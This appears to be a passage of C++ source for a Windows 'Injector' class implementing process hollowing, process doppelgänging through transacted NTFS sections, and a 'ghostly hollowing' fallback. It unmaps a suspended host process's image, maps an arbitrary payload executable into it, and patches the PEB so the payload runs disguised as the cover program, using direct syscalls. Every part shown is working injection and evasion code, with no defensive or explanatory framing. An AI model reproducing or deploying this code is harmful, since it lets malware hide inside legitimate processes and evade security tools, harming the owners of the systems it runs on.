    HANDLE hTransaction = nullptr;
    NTSTATUS st = selfMm.Syscall(
        "NtCreateTransaction",
        &hTransaction,
        reinterpret_cast<void*>(static_cast<uintptr_t>(kTransactionAllAccess)),
        &oa,
        nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
    if (st != 0 || !hTransaction) return nullptr;

    HANDLE hWriter = CreateFileTransactedW(
        tempFile, GENERIC_WRITE | GENERIC_READ, 0, nullptr, CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, nullptr, hTransaction, nullptr, nullptr);
    if (hWriter == INVALID_HANDLE_VALUE) {
        selfMm.Syscall("NtRollbackTransaction", hTransaction, reinterpret_cast<void*>(TRUE));
        selfMm.Close(hTransaction);
        return nullptr;
    }

    DWORD written = 0;
    bool wrote = WriteFile(hWriter, payload.data(), static_cast<DWORD>(payload.size()),
                           &written, nullptr) && written == payload.size();
    CloseHandle(hWriter);
    if (!wrote) {
        selfMm.Syscall("NtRollbackTransaction", hTransaction, reinterpret_cast<void*>(TRUE));
        selfMm.Close(hTransaction);
        return nullptr;
    }

    HANDLE hReader = CreateFileTransactedW(
        tempFile, GENERIC_READ, FILE_SHARE_WRITE | FILE_SHARE_READ, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr, hTransaction, nullptr, nullptr);
    if (hReader == INVALID_HANDLE_VALUE) {
        selfMm.Syscall("NtRollbackTransaction", hTransaction, reinterpret_cast<void*>(TRUE));
        selfMm.Close(hTransaction);
        return nullptr;
    }

    HANDLE hSection = nullptr;
    st = selfMm.Syscall(
        "NtCreateSection", &hSection,
        reinterpret_cast<void*>(static_cast<uintptr_t>(SECTION_ALL_ACCESS)),
        nullptr, nullptr,
        reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_READONLY)),
        reinterpret_cast<void*>(static_cast<uintptr_t>(kSecImage)),
        hReader);
    CloseHandle(hReader);

    selfMm.Syscall("NtRollbackTransaction", hTransaction, reinterpret_cast<void*>(TRUE));
    selfMm.Close(hTransaction);
    DeleteFileW(tempFile);

    if (st != 0 || !hSection) return nullptr;
    return hSection;
}

bool Injector::ProcessHollow(const std::wstring& hostExe, const std::string& payloadExe,
                             SpawnedProcess& out, bool resume) {
    out = {};
    if (hostExe.empty() || payloadExe.empty()) return false;

    std::vector<uint8_t> payloadBytes;
    if (!ReadFileBytes(payloadExe, payloadBytes)) return false;

    DWORD entryRva = 0;
    try {
        auto hdr = ParsePE(payloadBytes);
        entryRva = hdr.nt_headers->OptionalHeader.AddressOfEntryPoint;
    } catch (const std::exception& e) {
        std::cerr << "[-] Payload parse: " << e.what() << std::endl;
        return false;
    }

    // SEC_IMAGE section from payload file (required on modern Windows for main EXE)
    std::wstring payloadW = AnsiToWide(payloadExe.c_str());
    HANDLE hFile = CreateFileW(payloadW.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Open payload failed: " << GetLastError() << std::endl;
        return false;
    }

    MemoryManager selfMm(GetCurrentProcess());
    HANDLE hSection = nullptr;
    NTSTATUS st = selfMm.Syscall(
        "NtCreateSection",
        &hSection,
        reinterpret_cast<void*>(static_cast<uintptr_t>(SECTION_ALL_ACCESS)),
        nullptr,
        nullptr,
        reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_READONLY)),
        reinterpret_cast<void*>(static_cast<uintptr_t>(kSecImage)),
        hFile);
    CloseHandle(hFile);
    if (st != 0 || !hSection) {
        std::cerr << "[-] NtCreateSection(payload) failed: 0x" << std::hex << st << std::endl;
        return false;
    }

    STARTUPINFOW si{ sizeof(si) };
    PROCESS_INFORMATION pi{};
    std::wstring cmd = hostExe;
    if (!CreateProcessW(hostExe.c_str(), cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
        std::cerr << "[-] CreateProcessW(suspended) failed: " << GetLastError() << std::endl;
        selfMm.Close(hSection);
        return false;
    }

    MemoryManager mm(pi.hProcess);
    bool ok = false;
    void* remoteBase = nullptr;

    do {
        ProcessBasicInfoLocal pbi{};
        st = mm.Syscall(
            "NtQueryInformationProcess",
            pi.hProcess,
            reinterpret_cast<void*>(static_cast<uintptr_t>(0)),
            &pbi,
            reinterpret_cast<void*>(static_cast<uintptr_t>(sizeof(pbi))),
            nullptr);
        if (st != 0 || !pbi.PebBaseAddress) {
            std::cerr << "[-] NtQueryInformationProcess failed: 0x" << std::hex << st << std::endl;
            break;
        }

        void* peb = pbi.PebBaseAddress;
        void* oldBase = nullptr;
        if (!mm.Read(static_cast<uint8_t*>(peb) + kPebImageBaseOffset, &oldBase, sizeof(oldBase))) {
            break;
        }
        if (oldBase) {
            mm.Syscall("NtUnmapViewOfSection", pi.hProcess, oldBase);
        }

        remoteBase = oldBase; // prefer original base
        SIZE_T viewSize = 0;
        LARGE_INTEGER sectionOffset{};
        constexpr ULONG kViewUnmap = 2;
        st = mm.Syscall(
            "NtMapViewOfSection",
            hSection,
            pi.hProcess,
            &remoteBase,
            nullptr,                                      // ZeroBits
            nullptr,                                      // CommitSize
            &sectionOffset,
            &viewSize,
            reinterpret_cast<void*>(static_cast<uintptr_t>(kViewUnmap)),
            nullptr,                                      // AllocationType
            reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_EXECUTE_READ)));
        if (st != 0 || !remoteBase) {
            // Retry without base preference
            remoteBase = nullptr;
            viewSize = 0;
            st = mm.Syscall(
                "NtMapViewOfSection",
                hSection,
                pi.hProcess,
                &remoteBase,
                nullptr, nullptr, &sectionOffset, &viewSize,
                reinterpret_cast<void*>(static_cast<uintptr_t>(kViewUnmap)),
                nullptr,
                reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_EXECUTE_READ)));
        }
        if (st != 0 || !remoteBase) {
            std::cerr << "[-] NtMapViewOfSection failed: 0x" << std::hex << st << std::endl;
            break;
        }

        if (!UpdatePebImageBase(mm, peb, remoteBase)) break;

        // Only rewrite params when cover path differs from payload path
        if (_wcsicmp(hostExe.c_str(), payloadW.c_str()) != 0) {
            if (!SetupProcessParameters(mm, peb, payloadW)) break;
        }

        void* entry = static_cast<uint8_t*>(remoteBase) + entryRva;

        // Leave context alone — LdrInitializeThunk maps imports for the new SEC_IMAGE.
        out.hProcess = pi.hProcess;
        out.hThread = pi.hThread;
        out.pid = pi.dwProcessId;
        out.imageBase = remoteBase;
        out.entryPoint = entry;
        ok = true;

        if (resume) {
            ULONG prev = 0;
            if (mm.Syscall("NtResumeThread", pi.hThread, &prev) != 0) ok = false;
        }
    } while (false);

    selfMm.Close(hSection);

    if (!ok) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        out = {};
        return false;
    }
    return true;
}

bool Injector::ProcessDoppelgang(const std::wstring& coverExe, const std::string& payloadExe,
                                 SpawnedProcess& out, bool resume) {
    // Practical doppelgänging on modern Windows:
    // 1) Try TxF section (classic)
    // 2) Else write payload to a temp PE and hollow via SEC_IMAGE (ghostly hollowing)
    // coverExe is used as CreateProcess image when TxF section maps into it; for the
    // ghostly path we spawn the temp PE so ImagePathName matches the section source.
    out = {};
    if (coverExe.empty() || payloadExe.empty()) return false;

    std::vector<uint8_t> payload;
    if (!ReadFileBytes(payloadExe, payload)) {
        std::cerr << "[-] Failed to read payload" << std::endl;
        return false;
    }

    try {
        auto hdr = ParsePE(payload);
        if (hdr.nt_headers->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
            std::cerr << "[-] Payload must be x64" << std::endl;
            return false;
        }
    } catch (const std::exception& e) {
        std::cerr << "[-] Payload PE parse: " << e.what() << std::endl;
        return false;
    }

    HANDLE hSection = CreateTransactedSection(payload);
    if (hSection) {
        // TxF succeeded — map into suspended cover (original doppelgänging shape).
        MemoryManager selfMm(GetCurrentProcess());
        STARTUPINFOW si{ sizeof(si) };
        PROCESS_INFORMATION pi{};
        std::wstring cmd = coverExe;
        if (!CreateProcessW(coverExe.c_str(), cmd.data(), nullptr, nullptr, FALSE,
                            CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
            selfMm.Close(hSection);
            hSection = nullptr;
        } else {
            MemoryManager mm(pi.hProcess);
            bool ok = false;
            void* remoteBase = nullptr;
            DWORD entryRva = 0;
            {
                auto hdr = ParsePE(payload);
                entryRva = hdr.nt_headers->OptionalHeader.AddressOfEntryPoint;
            }
            do {
                ProcessBasicInfoLocal pbi{};
                NTSTATUS st = mm.Syscall(
                    "NtQueryInformationProcess", pi.hProcess,
                    reinterpret_cast<void*>(static_cast<uintptr_t>(0)), &pbi,
                    reinterpret_cast<void*>(static_cast<uintptr_t>(sizeof(pbi))), nullptr);
                if (st != 0 || !pbi.PebBaseAddress) break;
                void* oldBase = nullptr;
                mm.Read(static_cast<uint8_t*>(pbi.PebBaseAddress) + kPebImageBaseOffset,
                        &oldBase, sizeof(oldBase));
                if (oldBase) mm.Syscall("NtUnmapViewOfSection", pi.hProcess, oldBase);

                remoteBase = oldBase;
                SIZE_T viewSize = 0;
                LARGE_INTEGER sectionOffset{};
                constexpr ULONG kViewUnmap = 2;
                st = mm.Syscall(
                    "NtMapViewOfSection", hSection, pi.hProcess, &remoteBase,
                    nullptr, nullptr, &sectionOffset, &viewSize,
                    reinterpret_cast<void*>(static_cast<uintptr_t>(kViewUnmap)), nullptr,
                    reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_EXECUTE_READ)));
                if (st != 0 || !remoteBase) {
                    remoteBase = nullptr;
                    viewSize = 0;
                    st = mm.Syscall(
                        "NtMapViewOfSection", hSection, pi.hProcess, &remoteBase,
                        nullptr, nullptr, &sectionOffset, &viewSize,
                        reinterpret_cast<void*>(static_cast<uintptr_t>(kViewUnmap)), nullptr,
                        reinterpret_cast<void*>(static_cast<uintptr_t>(PAGE_EXECUTE_READ)));
                }
                if (st != 0 || !remoteBase) break;
                if (!UpdatePebImageBase(mm, pbi.PebBaseAddress, remoteBase)) break;

                out.hProcess = pi.hProcess;
                out.hThread = pi.hThread;
                out.pid = pi.dwProcessId;
                out.imageBase = remoteBase;
                out.entryPoint = static_cast<uint8_t*>(remoteBase) + entryRva;
                ok = true;
                if (resume) {
                    ULONG prev = 0;
                    ok = mm.Syscall("NtResumeThread", pi.hThread, &prev) == 0;
                }
            } while (false);
            selfMm.Close(hSection);
            hSection = nullptr;
            if (ok) return true;
            TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            out = {};
        }
    }

    // Ghostly hollowing: materialize payload as a temp PE whose path matches ImagePathName.
    wchar_t tempPath[MAX_PATH]{};
    wchar_t tempFile[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tempPath) ||
        !GetTempFileNameW(tempPath, L"qdm", 0, tempFile)) {
        return false;
    }
    {
        HANDLE h = CreateFileW(tempFile, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h == INVALID_HANDLE_VALUE) return false;
        DWORD written = 0;
        bool okWrite = WriteFile(h, payload.data(), static_cast<DWORD>(payload.size()), &written, nullptr) &&
                       written == payload.size();
        CloseHandle(h);
        if (!okWrite) {
            DeleteFileW(tempFile);
            return false;
        }
    }

    // Reuse ProcessHollow: SEC_IMAGE of temp + suspended temp process + Ldr resume.
    char tempA[MAX_PATH]{};
    WideCharToMultiByte(CP_ACP, 0, tempFile, -1, tempA, MAX_PATH, nullptr, nullptr);
    bool ok = ProcessHollow(tempFile, tempA, out, resume);
    // Best-effort cleanup; may fail while the image section holds the file.
    DeleteFileW(tempFile);
    return ok;
}

} // namespace qmem
